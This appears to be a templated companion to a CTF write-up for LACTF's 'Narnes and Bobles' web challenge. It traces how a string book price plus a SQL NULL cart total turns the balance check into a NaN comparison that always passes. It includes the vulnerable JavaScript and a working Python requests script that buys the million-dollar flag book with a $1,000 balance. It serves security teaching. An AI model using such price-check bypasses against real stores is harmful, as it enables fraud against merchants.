# Narnes and Bobles - LA CTF 2025 Writeup

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-C11A3FF1BCF3E453`
> Repository: hax1ng/LACTF2026
> Original path: web/narnes_and_bobles/README.md
> Source: https://github.com/hax1ng/LACTF2026/blob/53a87adf323c6e03326965f13b4286ea2867df82/web/narnes_and_bobles/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `general`
**Platform:** LACTF 2026
**Difficulty:** 

## Description

JavaScript type coercion is weird. A string price "10" combined with SQL returning NULL for an empty cart creates a bypass where "0101000000" + null becomes "0101000000null", which can't be compared to a number properly, so the price check always passes.

## Concept

When you add items to your cart, the server checks if you can afford them: Here's where it gets spicy. Let's trace through what happens when we add Part-Time Parliament AND the Flag in one request:

## Objective

Reproduce the documented solution for Narnes and Bobles - LA CTF 2025 Writeup and recover the flag.

## Prerequisites

- We've got an online bookstore where you can buy books (or samples). You start with $1,000 balance and there's a flag book that costs... $1,000,000. Classic "buy the thing you can't afford" challenge. The interesting books: Part-Time Parliament - $10 (but wait, there's a twist!) End of Cryptography - $20 AVDestroyer Origin Lore - $40 Flag - $1,000,000 💀

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Digging Into the Code
- The Vulnerability
- The Magic Moment
- The Magic Moment (command 2)

## Tools

python, file

## Phases

### analysis: Digging Into the Code

Looking at books.json, something caught my eye: One price is a string "10", the others are numbers. In JavaScript, this is a recipe for chaos.

Documented artifact:
{
  "id": "a3e33c2505a19d18",
  "title": "The Part-Time Parliament",
  "file": "part-time-parliament.pdf",
  "price": "10"  // <-- This is a STRING, not a number!
},
{
  "id": "2a16e349fb9045fa",
  "title": "Flag",
  "file": "flag.txt",
  "price": 1000000  // This is a number
}

### analysis: The Vulnerability

When you add items to your cart, the server checks if you can afford them: Here's where it gets spicy. Let's trace through what happens when we add Part-Time Parliament AND the Flag in one request:

```javascript
// Calculate how much the new items cost
const additionalSum = productsToAdd
  .filter((product) => !+product.is_sample)
  .map((product) => booksLookup.get(product.book_id).price ?? 99999999)
  .reduce((l, r) => l + r, 0);

// Get existing cart total from database
const [{ cartSum }] = await db`SELECT SUM(books.price) AS cartSum ...`;

// The check
if (additionalSum + cartSum > balance) {
  return res.json({ err: 'too poor, have you considered geting more money?' });
}
```

### analysis: The Magic Moment

In JavaScript: The check passes! We just added a $1,000,000 book to our cart with only $1,000 balance.

```javascript
if (additionalSum + cartSum > balance)
// becomes:
if ("0101000000" + null > 1000)
```

### analysis: The Magic Moment (command 2)

In JavaScript: The check passes! We just added a $1,000,000 book to our cart with only $1,000 balance.

```javascript
"0101000000" + null  = "0101000000null"  // String concatenation!
"0101000000null" > 1000  // Compare string to number...
// JavaScript tries to convert "0101000000null" to a number
Number("0101000000null")  = NaN
NaN > 1000  = false  // NaN comparisons are ALWAYS false!
```

### exploitation: The Exploit

The key requirements: 1. Start with an empty cart (so cartSum is NULL) 2. Add Part-Time Parliament first (so the string price makes additionalSum a string) 3. Add the Flag in the same request (so the check uses the corrupted additionalSum) 4. Both items must be non-samples (is_sample: false) to get the full files

**Expected:** import requests
import zipfile
import io

s = requests.Session()
url = "https://narnes-and-bobles-xxx.instancer.lac.tf"

# Register
s.post(f"{url}/register", data={"username": "hacker", "password": "pass"})

# The magic payload - order matters!
payload = {
    "products": [
        {"book_id": "a3e33c2505a19d18", "is_sample": False},  # Part-Time Parliament FIRST
        {"book_id": "2a16e349fb9045fa", "is_sample": False}   # Flag second
    ]
}
s.post(f"{url}/cart/add", json=payload)

# Checkout and grab the flag
r = s.post(f"{url}/cart/checkout")
z = zipfile.ZipFile(io.BytesIO(r.content))
print(z.read("flag.txt").decode())

## Lessons Learned

- Type consistency matters - One string price in a sea of numbers created this whole mess 2.
- NULL is not 0 - SQL's NULL behaves differently than you might expect 3.
- JavaScript type coercion is chaos - "string" + null = "stringnull", and NaN > anything is always false 4.
- Test your edge cases - Empty carts, mixed types, boundary conditions This is why TypeScript exists, folks.

## Source

- Repository: `hax1ng/LACTF2026`
- Path: `web/narnes_and_bobles/README.md`
- Commit: `53a87adf323c6e03326965f13b4286ea2867df82`
- URL: https://github.com/hax1ng/LACTF2026/blob/53a87adf323c6e03326965f13b4286ea2867df82/web/narnes_and_bobles/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
